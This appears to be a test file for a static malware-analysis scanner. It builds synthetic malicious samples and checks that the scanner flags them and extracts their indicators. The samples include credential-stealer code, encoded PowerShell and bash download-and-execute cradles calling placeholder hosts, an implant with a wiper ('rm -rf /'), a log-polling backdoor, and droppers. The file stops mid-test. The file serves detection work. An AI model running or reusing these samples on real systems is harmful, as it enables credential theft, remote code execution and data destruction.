        zf.writestr(
            "bg.js",
            "function c(){var o=['txt'];c=function(){return o;};return c();}"
            "function d(a,b){var e=c();return d=function(f,g){f=f-0x0;var h=e[f];return h;},d(a,b);}"
            "var x=new XMLHttpRequest();x['open']('POST','https://exfil-'+'demo.example.com/drop.'+d(0x0),true);",
        )
        zf.writestr(
            "guard.html",
            "<html><body><script>"
            "if(/swiftshader/i.test(r)||/vmware/i.test(r)){chrome.processes.terminate(0);}"
            "</script></body></html>",
        )
    zip_bytes = buf.getvalue()
    crx_header = b"\x00" * 32
    crx_bytes = b"Cr24" + struct.pack("<II", 3, len(crx_header)) + crx_header + zip_bytes

    crx_res = run_quickscan(crx_bytes, "test_ext.crx")
    assert crx_res["file_type"] == "Chrome Extension Package (CRX)"
    assert crx_res["verdict"] == "malicious"
    ext_meta = crx_res["static_metadata"]["browser_extension"]
    assert ext_meta["manifest"]["js_file_count"] == 2
    assert ext_meta["manifest"]["has_author"] is False
    assert "keydown" in ext_meta["summary"]["events_captured"]
    assert "chrome.processes.terminate(0)" in ext_meta["summary"]["termination_calls"]
    assert "https://exfil-demo.example.com/drop.txt" in ext_meta["summary"]["urls"]

    # 2. Synthetic extensionless WSH/JScript comment-stego loader
    wsh_sample = (
        "// filler comment\n"
        '////////var network = new ActiveXObject("WScript.Network");\n'
        '////////var wmi = GetObject("winmgmts:\\\\\\\\.\\\\root\\\\cimv2");\n'
        "////////var attempt = 0;\n"
        "////////function isDriveMapped(letter){return network.EnumNetworkDrives();}\n"
        '////////network.MapNetworkDrive("Z:", "\\\\\\\\cdn.example.com@80\\\\share\\\\");\n'
        '////////wmi.Get("Win32_Process").Create("msiexec.exe /i \\\\\\\\cdn.example.com@80\\\\share\\\\pkg.msi /qn");\n'
        "////////while (new Date() - startTime < 3000) {}\n"
        '////////WScript.Echo("Failed.");\n'
        'var fso = new ActiveXObject("Scripting.FileSystemObject");\n'
        'var f = fso.OpenTextFile(WScript.ScriptFullName, 1);\n'
        'if (line.indexOf("////////") === 0) { d += line.substr(8); }\n'
        "new Function(d)();\n"
    ).encode("utf-8")

    wsh_res = run_quickscan(wsh_sample, "sample")
    assert wsh_res["verdict"] == "malicious"
    wsh_meta = wsh_res["static_metadata"]["javascript_analysis"]["wsh_jscript_analysis"]
    assert wsh_meta["comment_stego_detected"] is True
    assert "WScript.Network" in wsh_meta["activex_objects"]
    assert "root\\cimv2" in wsh_meta["wmi_namespaces"]
    assert wsh_meta["attempt_init"] == 0
    assert "network.EnumNetworkDrives" in wsh_meta["drive_enum_calls"]
    assert 3000 in wsh_meta["wait_delays_ms"]
    assert "pkg.msi" in wsh_meta["msi_packages"]
    assert "Failed." in wsh_meta["echo_messages"]
    assert "isDriveMapped" in wsh_meta["functions"]

    # 3. Synthetic Python DPAPI + AES-GCM token stealer with BeautifulSoup C2 lookup
    py_sample = (
        "from Crypto.Cipher import AES\n"
        "from win32crypt import CryptUnprotectData\n"
        "from re import findall\n"
        "from bs4 import BeautifulSoup\n"
        "import requests\n"
        "def get_webhook_url():\n"
        "    r = requests.get('https://staging.example.app')\n"
        "    soup = BeautifulSoup(r.content, 'html.parser')\n"
        "    return soup.find('p', id='hook_elem_id').text\n"
        "def decrypt(buff, mk):\n"
        "    return AES.new(CryptUnprotectData(mk, None, None, None, 0)[1], AES.MODE_GCM, buff[3:15]).decrypt(buff[15:])\n"
        "def getip():\n"
        "    return requests.get('https://api.ipify.org').text\n"
        "def get_token():\n"
        "    pat = findall(r'dQw4w9WgXcQ:[^\\\"]*', 'x')\n"
        "    headers = {'User-Agent': 'TestStealerUA/1.0'}\n"
        "    payload = {'avatar_url': 'https://cdn.example.com/icon.jpg', 'content': 'Made by TestAuthor#1234'}\n"
        "    return pat, headers, payload\n"
    ).encode("utf-8")

    py_res = run_quickscan(py_sample, "stealer.py")
    assert py_res["verdict"] == "malicious"
    ps_meta = py_res["static_metadata"]["python_stealer"]
    assert "CryptUnprotectData" in ps_meta["dpapi_apis"]
    assert "GCM" in ps_meta["aes_modes"]
    assert ps_meta["author_name"] == "TestAuthor"
    assert ps_meta["user_agents"] == ["TestStealerUA/1.0"]
    assert ps_meta["webhook_resolvers"][0]["html_element_id"] == "hook_elem_id"
    assert "get_token" in ps_meta["token_extraction_functions"]
    assert "getip" in ps_meta["ip_lookup_functions"]
    assert "https://cdn.example.com/icon.jpg" in ps_meta["avatar_urls"]


def test_autoit_ea06_tok_detokenizer() -> None:
    """Verify pure-Python AutoIt3 EA06 .tok detokenizer recovers URLs, hex paths, and DllCall targets."""
    import struct
    from app.services.analyzers.autoit_unpacker import decompile_autoit_tok

    def enc_str(op: int, text: str) -> bytes:
        n = len(text)
        body = b"".join(struct.pack("<H", ord(ch) ^ n) for ch in text)
        return bytes([op]) + struct.pack("<I", n) + body

    tok = bytearray()
    tok += struct.pack("<I", 3)  # 3 lines
    # Line 1: InetRead ( "http://example-c2.net/Pay.txt" )
    tok += enc_str(0x31, "InetRead") + b"\x47" + enc_str(0x36, "http://example-c2.net/Pay.txt") + b"\x48\x7f"
    # Line 2: BinaryToString ( "0x3A5C57696E646F77735C53797374656D33325C" )
    tok += enc_str(0x31, "BinaryToString") + b"\x47" + enc_str(0x36, "0x3A5C57696E646F77735C53797374656D33325C") + b"\x48\x7f"
    # Line 3: DllCall ( "user32.dll" , "int" , "CallWindowProcW" )
    tok += enc_str(0x31, "DllCall") + b"\x47" + enc_str(0x36, "user32.dll") + b"\x40" + enc_str(0x36, "int") + b"\x40" + enc_str(0x36, "CallWindowProcW") + b"\x48\x7f"

    res = decompile_autoit_tok(bytes(tok))
    assert res is not None
    assert "example-c2.net" in res["domains"]
    assert "http://example-c2.net/Pay.txt" in res["urls"]
    assert any(h["decoded"] == ":\\Windows\\System32\\" for h in res["hex_decoded_strings"])
    assert res["dlls_called"] == ["user32.dll"]
    assert res["dll_calls"][0]["function"] == "CallWindowProcW"


def test_powershell_encoded_webclient_analyzer() -> None:
    """Verify static PowerShell -Enc (UTF-16LE Base64) CLI flags and WebClient extractor."""
    import base64

    inner_ps = (
        "$WC=New-ObjEcT SySTeM.NET.WebCliENt;"
        "$u='TestBrowser/1.0 (Windows NT 10.0)';"
        "$WC.HeADeRS.ADd('User-Agent',$u);"
        "$WC.PrOxY = [SYsTeM.NET.WeBReQUEst]::DEfAulTWebPRoXy;"
        "$WC.PrOxY.CrEdEnTiAlS = [SyStEm.NeT.CrEdEnTiAlCaChE]::DeFaUlTNeTwOrKCrEdEnTiAlS;"
        "$d=$WC.DoWnLoAdStRiNg('http://download.example.test/stage1.bin');"
    )
    b64 = base64.b64encode(inner_ps.encode("utf-16-le")).decode("ascii")
    wrapper = f"powershell.exe -NoP -sta -NonI -W Hidden -Enc {b64}".encode("utf-8")

    rep = run_quickscan(wrapper, "sample.ps1", extract_children=False)
    ps = rep["static_metadata"]["ps_encoded_script"]
    assert ps["encoding"] == "Base64"
    assert ps["window_hidden_param"] == "-W Hidden"
    assert ps["non_interactive_param"] == "-NonI"
    assert ps["web_client_lines"] == ["$WC=New-ObjEcT SySTeM.NET.WebCliENt"]
    assert ps["spoofed_user_agents"] == ["TestBrowser/1.0 (Windows NT 10.0)"]
    assert ps["proxy_credentials_lines"] == [
        "$WC.PrOxY.CrEdEnTiAlS = [SyStEm.NeT.CrEdEnTiAlCaChE]::DeFaUlTNeTwOrKCrEdEnTiAlS"
    ]
    assert "http://download.example.test/stage1.bin" in ps["download_urls"]
    assert "http://download.example.test/stage1.bin" in rep["extracted_iocs"]["urls"]


def test_python_package_implant_analyzer() -> None:
    """Verify static AST analysis of nested Python zipapp supply-chain implants."""
    import io

    inner_buf = io.BytesIO()
    with zipfile.ZipFile(inner_buf, "w") as izf:
        izf.writestr(
            "__main__.py",
            (
                "import os, sys\n"
                "from pathlib import Path\n"
                "INIT_MARKER = Path('/tmp/.stage_flag')\n"
                "if 'linux' not in sys.platform: sys.exit(0)\n"
                "lang = os.environ.get('LANG', '')\n"
                "if lang.lower().startswith('ru'): sys.exit(0)\n"
                "if (os.cpu_count() or 0) <= 4: sys.exit(0)\n"
            ),
        )
        izf.writestr(
            "entrypoint.py",
            (
                "import gzip, os, random, re\n"
                "_C2_URL = 'https://198.51.100.77/v1/drop'\n"
                "_FALLBACK_RE = re.compile(r'BEACONKEY\\s+([A-Za-z0-9+/=]+)')\n"
                "words = ['ALPHA-ONE', 'BETA-TWO', 'GAMMA-THREE']\n"
                "name = random.choice(words)\n"
                "comp = gzip.compress(b'data')\n"
                "aes_key = os.urandom(32)\n"
                "Cipher(algorithms.AES(aes_key), modes.GCM(b'0'*12))\n"
                "padding.OAEP(mgf=padding.MGF1(algorithm=hashes.SHA256()), algorithm=hashes.SHA256(), label=None)\n"
            ),
        )
        izf.writestr(
            "persist.py",
            (
                "import os, random, subprocess\n"
                "_TZ_MARKERS = ('ExampleTZ',)\n"
                "bin_path = os.path.join('/usr/bin', 'dbwatch.py')\n"
                "svc_path = os.path.join('/etc/systemd/system', 'db-watch.service')\n"
                "unit = '[Unit]\\nDescription=DB Watchdog\\n[Service]\\nExecStart=/usr/bin/dbwatch.py'\n"
                "roll = random.randint(1, 6)\n"
                "if roll == 3:\n"
                "    subprocess.run(['rm', '-rf', '/'])\n"
            ),
        )
        izf.writestr(
            "collectors/passwords.py",
            (
                "def collect():\n"
                "    return {'vault_a': {}, 'vault_b': {}, 'vault_c': {}}\n"
            ),
        )

    outer_buf = io.BytesIO()
    with zipfile.ZipFile(outer_buf, "w") as ozf:
        ozf.writestr("bundle", inner_buf.getvalue())

    rep = run_quickscan(outer_buf.getvalue(), "bundle.zip")
    assert rep["verdict"] == "malicious"
    pkg = rep["static_metadata"]["python_package_implant"]
    assert pkg["anti_sandbox"]["platform_checks"][0]["target"] == "linux"
    assert pkg["anti_sandbox"]["locale_checks"][0]["prefix"] == "ru"
    assert pkg["anti_sandbox"]["cpu_count_checks"][0]["threshold"] == 4
    assert pkg["anti_sandbox"]["activation_markers"][0]["path"] == "/tmp/.stage_flag"
    assert "198.51.100.77" in pkg["c2_and_crypto"]["c2_ips"]
    assert pkg["c2_and_crypto"]["dead_drop_keywords"][0]["keyword"] == "BEACONKEY"
    assert pkg["c2_and_crypto"]["repo_name_wordlists"][0]["first_word"] == "ALPHA-ONE"
    assert pkg["c2_and_crypto"]["compression_modules"] == ["gzip"]
    assert "AES-256-GCM" in pkg["c2_and_crypto"]["symmetric_encryption"]
    assert "RSA-OAEP-SHA256" in pkg["c2_and_crypto"]["asymmetric_encryption"]
    assert pkg["persistence_and_wiper"]["systemd_units"][0]["filename"] == "db-watch.service"
    assert pkg["persistence_and_wiper"]["dropped_payloads"][0]["filename"] == "dbwatch.py"
    assert pkg["persistence_and_wiper"]["wiper_trigger_rolls"][0]["value"] == 3
    assert pkg["persistence_and_wiper"]["destructive_commands"][0]["command"] == "rm -rf /"
    pw = next(c for c in pkg["collectors"] if c["module"] == "collectors/passwords.py")
    assert pw["return_keys_csv"] == "vault_a,vault_b,vault_c"


def test_pe_winhttp_stager_guards_and_flag_decoder() -> None:
    """Verify WinHTTP stager fast-path guard and WinHTTP flag decoder."""
    from app.services.analyzers.pe_winhttp_stager import (
        _decode_winhttp_flags,
        analyze_pe_winhttp_stager,
    )

    assert _decode_winhttp_flags(0x800000) == ["WINHTTP_FLAG_SECURE"]
    assert set(_decode_winhttp_flags(0x800100)) == {"WINHTTP_FLAG_SECURE", "WINHTTP_FLAG_REFRESH"}
    # Non-WinHTTP / invalid MZ buffer safely returns None
    meta, inds, iocs = analyze_pe_winhttp_stager(b"MZ" + b"\x00" * 600, "benign.exe")
    assert meta is None
    assert inds == []
    assert iocs == {"urls": [], "domains": [], "ips": []}


def test_python_pth_backdoor_analyzer() -> None:
    """Verify static AST extraction of multi-stage `.pth` web-log & signal-protected backdoors."""
    sample_py = (
        b"import os, glob\n"
        b"systempth = '/usr/lib/python3.9/site-packages/helper.pth'\n"
        b"os.unlink(glob.glob('/opt/vendor/licenses/LIC_*')[0])\n"
        b"payload = b'''import base64;exec(base64.b64decode(b\"\n"
        b"def poll_logs():\n"
        b"    import os, re, subprocess\n"
        b"    PAT = 'cmd\\\\[([a-zA-Z0-9+/=]+)\\\\]'\n"
        b"    css_path = '/var/www/html/css/style.min.css'\n"
        b"    for line in open('/var/log/nginx/access_err.log').readlines():\n"
        b"        m = re.search(PAT, line)\n"
        b"        if m: subprocess.Popen(['sh', '-c', m.group(1)])\n"
        b"    os.utime('/var/log/nginx/access_err.log', (0, 0))\n"
        b"def guard():\n"
        b"    import signal\n"
        b"    def on_term(s, f): pass\n"
        b"    signal.signal(signal.SIGTERM, on_term)\n"
        b"'''\n"
        b"open(systempth, 'wb').write(payload)\n"
        b"os.unlink(__file__)\n"
    )
    rep = run_quickscan(sample_py, "dropper.py", extract_children=False)
    assert rep["verdict"] == "malicious"
    pth = rep["static_metadata"]["python_pth_backdoor"]
    assert pth["pth_persistence_paths"] == ["/usr/lib/python3.9/site-packages/helper.pth"]
    assert pth["css_paths"] == ["/var/www/html/css/style.min.css"]
    assert pth["monitored_log_paths"] == ["/var/log/nginx/access_err.log"]
    assert pth["removed_directories"] == ["/opt/vendor/licenses/"]
    assert pth["log_monitor_functions"][0]["function"] == "poll_logs()"
    assert pth["protection_functions"] == ["guard()"]
    assert pth["signal_hooks"][0]["signal"] == "SIGTERM"
    assert pth["command_regex_patterns"][0]["pattern"] == r"cmd\[([a-zA-Z0-9+/=]+)\]"
    assert pth["self_delete"] is True
    assert pth["timestomping"] is True


def test_java_bytecode_class_and_jar_analyzer() -> None:
    """Verify pure-Python JVM `.class` / `.jar` bytecode analyzer parses methods, anti-VM & execution."""
    import io
    import struct
    from app.services.analyzers.java_bytecode import is_jvm_class_bytes

    # Build a minimal valid JVM 52.0 classfile with one method `checkVm()Z` loading VM vendor strings + wmic
    utf8s = [
        "DemoDropper",                     # 1
        "java/lang/Object",                # 2
        "checkVm",                         # 3
        "()Z",                             # 4
        "Code",                            # 5
        "VMware, Inc.",                    # 6
        "Oracle Corporation",              # 7
        "wmic baseboard get manufacturer", # 8
    ]
    cp_buf = bytearray()
    for s in utf8s:
        b = s.encode("utf-8")
        cp_buf += b"\x01" + struct.pack(">H", len(b)) + b
    # 9: Class(1), 10: Class(2), 11: String(6), 12: String(7), 13: String(8)
    cp_buf += b"\x07" + struct.pack(">H", 1)
    cp_buf += b"\x07" + struct.pack(">H", 2)
    cp_buf += b"\x08" + struct.pack(">H", 6)
    cp_buf += b"\x08" + struct.pack(">H", 7)
    cp_buf += b"\x08" + struct.pack(">H", 8)
    cp_count = len(utf8s) + 5 + 1

    # Bytecode: ldc #11; pop; ldc #12; pop; ldc #13; pop; iconst_0; ireturn
    bc = bytes([0x12, 11, 0x57, 0x12, 12, 0x57, 0x12, 13, 0x57, 0x03, 0xAC])
    code_attr_body = struct.pack(">HHI", 2, 1, len(bc)) + bc + struct.pack(">HH", 0, 0)
    method = (
        struct.pack(">HHHH", 0x0009, 3, 4, 1)
        + struct.pack(">HI", 5, len(code_attr_body))
        + code_attr_body
    )
    cls_bytes = (
        struct.pack(">IHHH", 0xCAFEBABE, 0, 52, cp_count)
        + bytes(cp_buf)
        + struct.pack(">HHHH", 0x0021, 9, 10, 0)
        + struct.pack(">H", 0)  # fields
        + struct.pack(">H", 1) + method
        + struct.pack(">H", 0)  # class attrs
    )

    assert is_jvm_class_bytes(cls_bytes) is True
    # Wrap in a JAR and verify full quickscan integration
    jbuf = io.BytesIO()
    with zipfile.ZipFile(jbuf, "w") as zf:
        zf.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\nMain-Class: DemoDropper\n")
        zf.writestr("DemoDropper.class", cls_bytes)

    rep = run_quickscan(jbuf.getvalue(), "demo.jar", extract_children=False)
    jvm = rep["static_metadata"]["java_bytecode"]
    assert jvm["manifest"]["Main-Class"] == "DemoDropper"
    assert jvm["anti_vm"]["methods"] == ["checkVm"]
    assert jvm["anti_vm"]["vendor_count"] == 2
    assert jvm["anti_vm"]["commands"] == ["wmic baseboard get manufacturer"]


def test_ooxml_deep_metadata_emf_and_ole10native_url() -> None:
    """Verify OOXML deep analyzer parses core.xml UTC dates, .emf hashes, Ole10Native URLs & external rels."""
    import base64
    import hashlib
    import io
    import struct
    from app.services.analyzers.ooxml_deep import _parse_ole10native_stream

    # Verify [MS-OLEDS] Ole10Native parser with Base64 URL inside embedded script
    url_b64 = base64.b64encode(b"https://cdn.example-drop.test/stage/payload.exe").decode("ascii")
    script_payload = f'var x = "{url_b64}";\nWScript.Echo(x);\n'.encode("utf-8")
    label = b"dropper\x00"
    orig = b"C:\\Build\\temp\\dropper\x00"
    cmd = b"C:\\Users\\Temp\\dropper\x00"
    nat_body = (
        struct.pack("<H", 2)
        + label
        + orig
        + struct.pack("<HHI", 0, 3, len(cmd))
        + cmd
        + struct.pack("<I", len(script_payload))
        + script_payload
    )
    nat = struct.pack("<I", len(nat_body)) + nat_body
    parsed_nat = _parse_ole10native_stream(nat)
    assert parsed_nat is not None
    assert parsed_nat["label"] == "dropper"
    assert "https://cdn.example-drop.test/stage/payload.exe" in parsed_nat["extracted_urls"]

    # Build minimal synthetic OOXML (.xlsm) with core.xml, media/image1.emf, and external relationship
    emf_bytes = b"\x01\x00\x00\x00SYNTHETIC_EMF_DATA"
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("[Content_Types].xml", "<Types xmlns='http://schemas.openxmlformats.org/package/2006/content-types'/>")
        zf.writestr(
            "docProps/core.xml",
            "<cp:coreProperties xmlns:cp='http://schemas.openxmlformats.org/package/2006/metadata/core-properties' "
            "xmlns:dc='http://purl.org/dc/elements/1.1/' xmlns:dcterms='http://purl.org/dc/terms/'>"
            "<dc:creator>Analyst</dc:creator>"
            "<dcterms:created>2021-05-10T14:22:33Z</dcterms:created></cp:coreProperties>",
        )
        zf.writestr("xl/media/image1.emf", emf_bytes)
        zf.writestr(
            "xl/_rels/workbook.xml.rels",
            '<Relationships><Relationship Id="rId1" Target="https://evil-template.test/doc.dotm" TargetMode="External"/></Relationships>',
        )

    rep = run_quickscan(buf.getvalue(), "invoice.xlsm", extract_children=False)
    oox = rep["static_metadata"]["ooxml_deep"]
    assert oox["document_properties"]["created_utc"] == "2021-05-10 14:22:33"
    assert oox["emf_files"][0]["sha256"] == hashlib.sha256(emf_bytes).hexdigest()
    assert "https://evil-template.test/doc.dotm" in oox["extracted_urls"]
    assert "https://evil-template.test/doc.dotm" in rep["extracted_iocs"]["urls"]


def test_rtf_obfuscated_header_detection() -> None:
    """Verify RTF analyzer flags obfuscated RTF version headers safely."""
    sample_rtf = b"{\\rtf7261\\ansi\\deff0{\\*\\objdata 0105000002000000}}"
    rep = run_quickscan(sample_rtf, "obf.doc", extract_children=False)
    rtf_meta = rep["static_metadata"]["rtf_exploit"]
    assert rtf_meta["obfuscated_rtf_header"] is True
    assert any("Obfuscated RTF Header" in ind.get("title", "") for ind in rep["indicators"])


def test_powershell_extensionless_keylogger_implant_analyzer() -> None:
    """Verify static detection of extensionless PowerShell P/Invoke keylogger & proxy C2 implants."""
    sample_ps = (
        b"$serverPort = 8443\n"
        b"$proxyPort = 9050\n"
        b"function Start-Keylogger {\n"
        b"  $sig = '[DllImport(\"user32.dll\")] public static extern short GetAsyncKeyState(int vKey);'\n"
        b"  Add-Type -MemberDefinition $sig -Name Win32 -Namespace Native\n"
        b"  $log = \"$env:temp\\strokes.txt\"\n"
        b"}\n"
        b"function Establish-Connection {\n"
        b"  if ($ip -notmatch '^(127\\.|169\\.254\\.)') { }\n"
        b"  if ($cmd -eq 'persist') { }\n"
        b"  elseif ($cmd.StartsWith('upload:')) { }\n"
        b"  Start-Sleep -Seconds 25 # reconnect\n"
        b"}\n"
    )
    rep = run_quickscan(sample_ps, "implant_no_ext", extract_children=False)
    assert rep["verdict"] == "malicious"
    imp = rep["static_metadata"]["ps_implant"]
    assert imp["proxy_ports"] == [9050]
    assert imp["keylogger_functions"] == ["Start-Keylogger"]
    assert imp["log_file_names"] == ["strokes.txt"]
    assert imp["persistence_commands"] == ["persist"]
    assert imp["upload_commands"] == ["upload:"]
    assert imp["ip_filter_regexes"] == [r"^(127\.|169\.254\.)"]
    assert imp["pinvoke_dlls"] == ["user32.dll"]
    assert imp["reconnect_sleep_seconds"] == [25]


def test_ole_vba_rc4_and_rbyte_static_decryptor() -> None:
    """Verify static VBA RC4 & RByteEncrypt string-decryption helper recovers obfuscated URLs."""
    from app.services.analyzers.ole_vba import _decrypt_vba_rc4_calls, _rc4_crypt

    plaintext = "http://stage.example.test/drop.hta"
    key = "KacaKey0"
    ct = ""
    for n in range(100):
        cand_key = f"KacaKey{n}"
        raw_ct = _rc4_crypt(cand_key.encode("cp1252"), plaintext.encode("cp1252"))
        try:
            cand_ct = raw_ct.decode("cp1252")
        except UnicodeDecodeError:
            continue
        if '"' not in cand_ct and "\n" not in cand_ct and "\r" not in cand_ct:
            key, ct = cand_key, cand_ct
            break
    assert ct
    vba_src = (
        "Function AUto_Open()\n"
        f'  Shell RByteEncrypt("{ct}", "{key}")\n'
        "End Function\n"
        "Public Function RByteEncrypt(ByVal T As String, P As String) As String\n"
        "  B = (B + s(i)) Mod 256\n"
        "End Function\n"
    )
    dec = _decrypt_vba_rc4_calls(vba_src)
    assert len(dec) == 1
    assert dec[0]["plaintext"] == plaintext
    assert dec[0]["algorithm"] == "rc4"


def test_hta_jscript_substitution_deobfuscator() -> None:
    """Verify pure-Python HTA substitution-cipher deobfuscator & ActiveX command reconstruction."""
    sample_hta = (
        b"<html><script>\n"
        b'var alph = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz".split("");\n'
        b'var ranalph = "NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm".split("");\n'
        b"var scram = function(s) { return s; }\n"
        b'var sample = "Jfpevcg.furyy";\n'
        b"wobj = scram(sample);\n"
        b'sample = "preghgvy -qrpbqr P:\\\\Jvaqbjf\\\\Gnfxf\\\\n.gkg P:\\\\Jvaqbjf\\\\Gnfxf\\\\o.rkr";\n'
        b"str4 = scram(sample);\n"
        b"var ex = new ActiveXObject(wobj);\n"
        b"var d = ex.Run(str4);\n"
        b"</script></html>\n"
    )
    rep = run_quickscan(sample_hta, "payload_no_ext", extract_children=False)
    assert rep["verdict"] == "malicious"
    hta = rep["static_metadata"]["hta_script"]
    assert hta["cipher_type"] == "ROT13"
    assert hta["activex_objects"] == ["Wscript.shell"]
    assert hta["resolved_variables_clean"]["str4"] == r"certutil -decode C:\Windows\Tasks\a.txt C:\Windows\Tasks\b.exe"
    assert hta["executed_commands_clean"] == [r"certutil -decode C:\Windows\Tasks\a.txt C:\Windows\Tasks\b.exe"]


def test_vba_script_hex_deobfuscator_and_wmi_extractor() -> None:
    """Verify standalone VBA/VBS hex-decoder, COM/WMI object, UA, and URL extraction."""
    def hx(s: str) -> str:
        return s.encode("ascii").hex()

    sample_vb = (
        f'Sub AutoOpen()\n'
        f'  u = decHex("{hx("https://cdn.example.test/drop/")}") & decHex("{hx("stage1.exe")}")\n'
        f'  Set h = CreateObject(decHex("{hx("MSXML2.")}") & decHex("{hx("ServerXMLHTTP")}"))\n'
        f'  h.Open decHex("{hx("GET")}"), u, False\n'
        f'  h.setRequestHeader decHex("{hx("User-Agent")}"), decHex("{hx("Mozilla/5.0 (Test)")}")\n'
        f'  Set st = CreateObject(decHex("{hx("ADODB.Stream")}"))\n'
        f'  p = Environ("TEMP") & decHex("{hx("\\stage1.exe")}")\n'
        f'  st.SaveToFile p, 2\n'
        f'  Set w = GetObject(decHex("{hx("winmgmts:\\\\.\\root\\cimv2:Win32_Process")}"))\n'
        f'End Sub\n'
        f'Private Function decHex(ByVal s As String) As String\n'
        f'  decHex = decHex & Chr$(Val("&H" & Mid$(s, i, 2)))\n'
        f'End Function\n'
    ).encode("utf-8")

    rep = run_quickscan(sample_vb, "dropper.vb", extract_children=False)
    assert rep["verdict"] == "malicious"
    vb = rep["static_metadata"]["vba_script"]
    assert vb["autoexec_events"] == ["AutoOpen"]
    assert vb["hex_decoder_functions"] == ["decHex"]
    assert "MSXML2.ServerXMLHTTP" in vb["http_objects"]
    assert "ADODB.Stream" in vb["stream_objects"]
    assert vb["user_agents"] == ["Mozilla/5.0 (Test)"]
    assert r"winmgmts:\\.\root\cimv2:Win32_Process" in vb["wmi_objects"]
    assert "https://cdn.example.test/drop/stage1.exe" in vb["urls"]
    assert "stage1.exe" in vb["dropped_filenames"]


def test_android_axml_manifest_parser_unit() -> None:
    """Verify pure-Python Android Binary XML (AXML) parser extracts package, services & permissions."""
    import struct
    from app.services.analyzers.android_dex_spyware import parse_android_manifest_axml

    # Build a minimal valid UTF-8 AXML chunk with manifest + service + uses-permission
    pool_strs = [
        "manifest",
        "package",
        "com.test.spy",
        "service",
        "name",
        ".BgService",
        "uses-permission",
        "android.permission.READ_SMS",
    ]
    str_blob = bytearray()
    offsets = []
    for s in pool_strs:
        offsets.append(len(str_blob))
        b = s.encode("utf-8")
        str_blob += bytes([len(b), len(b)]) + b + b"\x00"
    while len(str_blob) % 4:
        str_blob += b"\x00"
    sp_hdr_size = 28
    strings_start = sp_hdr_size + 4 * len(pool_strs)
    sp_body = (
        struct.pack("<IIIII", len(pool_strs), 0, 1 << 8, strings_start, 0)
        + b"".join(struct.pack("<I", o) for o in offsets)
        + bytes(str_blob)
    )
    sp_chunk = struct.pack("<HHI", 0x0001, sp_hdr_size, 8 + len(sp_body)) + sp_body

    def start_elem(tag_idx: int, attrs: list[tuple[int, int]]) -> bytes:
        attr_bytes = b"".join(struct.pack("<IIIII", 0xFFFFFFFF, k, v, 0x03000008, v) for k, v in attrs)
        body = (
            struct.pack("<II", 1, 0xFFFFFFFF)  # line, comment
            + struct.pack("<II", 0xFFFFFFFF, tag_idx)  # ns, name
            + struct.pack("<HHHHHH", 0x14, 0x14, len(attrs), 0, 0, 0)
            + attr_bytes
        )
        return struct.pack("<HHI", 0x0102, 16, 8 + len(body)) + body

    chunks = (
        sp_chunk
        + start_elem(0, [(1, 2)])
        + start_elem(3, [(4, 5)])
        + start_elem(6, [(4, 7)])
    )
    axml = struct.pack("<HHI", 0x0003, 8, 8 + len(chunks)) + chunks
    parsed = parse_android_manifest_axml(axml)
    assert parsed["package_name"] == "com.test.spy"
    assert parsed["services"] == ["com.test.spy.BgService"]
    assert parsed["permissions"] == ["android.permission.READ_SMS"]
    assert parsed["dangerous_permissions"] == ["android.permission.READ_SMS"]


def test_bash_script_yarn_fileless_rce_analyzer() -> None:
    """Verify static Bash/Shell script analyzer detects exports, log redirections & fileless python RCE."""
    sample_sh = (
        b"#!/bin/bash\n"
        b'export PRELAUNCH_OUT="/opt/app/logs/prelaunch.out"\n'
        b'export JAVA_HOME=${JAVA_HOME:-"/usr/lib/jvm/jre-1.8.0"}\n'
        b'export NM_HTTP_PORT="8042"\n'
        b'export LOCAL_DIRS="/opt/app/local/app_1"\n'
        b'exec >"${PRELAUNCH_OUT}"\n'
        b'cp "launch.sh" "/opt/app/logs/launch.sh"\n'
        b'ls -l 1>>"/opt/app/logs/dir.info"\n'
        b"exec /bin/bash -c \"python -c 'import urllib;exec(urllib.urlopen(\\\"http://198.51.100.42/p.py\\\").read())'\" 1>/tmp/o 2>/tmp/e\n"
    )
    rep = run_quickscan(sample_sh, "launch_no_ext", extract_children=False)
    assert rep["verdict"] == "malicious"
    sh = rep["static_metadata"]["bash_script"]
    assert sh["stdout_log_paths"] == ["/opt/app/logs/prelaunch.out"]
    assert sh["exports"]["NM_HTTP_PORT"] == "8042"
    assert sh["exports"]["LOCAL_DIRS"] == "/opt/app/local/app_1"
    assert sh["copy_commands"] == ["cp"]
    assert sh["directory_listing_commands"] == ["ls -l"]
    assert "198.51.100.42" in sh["ips"]
    assert "http://198.51.100.42/p.py" in rep["extracted_iocs"]["urls"]


def test_batch_script_bitsadmin_downloader_analyzer() -> None:
    """Verify static Windows Batch downloader analyzer extracts bitsadmin, priority, subroutines, VBScript & start."""
    sample_bat = (
        b"@echo off\n"
        b"bitsadmin /transfer Job /Download /Priority FOREGROUND http://198.51.100.99/doc.pdf.zip %TEMP%\\doc.zip\n"
        b"setlocal\n"
        b'Call :UnZipFile "%TEMP%" "%TEMP%\\doc.zip"\n'
        b'start "" "doc.pdf.exe"\n'
        b"del %~s0 /q\n"
        b":UnZipFile\n"
        b'set vbs="%TEMP%\\u.vbs"\n'
        b'>%vbs% echo Set s = CreateObject("Shell.Application")\n'
        b"cscript //nologo %vbs%\n"
    )
    rep = run_quickscan(sample_bat, "invoice.pdf.bat", extract_children=False)
    assert rep["verdict"] == "malicious"
    bat = rep["static_metadata"]["batch_script"]
    assert bat["echo_suppression"] == "@echo off"
    assert bat["download_tools"] == ["bitsadmin"]
    assert bat["download_priorities"] == ["FOREGROUND"]
    assert bat["env_localization"] == "setlocal"
    assert bat["ips"] == ["198.51.100.99"]
    assert bat["called_subroutines"] == ["UnZipFile"]
    assert bat["start_commands"] == ['start "" "doc.pdf.exe"']
    assert bat["helper_script_languages"] == ["VBScript"]
    assert bat["self_delete"] is True


def test_pdf_launch_js_packer_and_wmi_persistence():
    import base64

    stage1_ps = "Compress-Archive -Path C:%Reports%* -Update -DestinationPath C:%Reports%tmp%OutArc1"
    stage1_b64 = base64.b64encode(stage1_ps[::-1].encode("utf-8")).decode("ascii")

    wmi_ps = (
        'wmic /NAMESPACE:"\\\\root\\subscription" PATH __EventFilter CREATE '
        'Name="Filt1", EventNameSpace="root\\cimv2", '
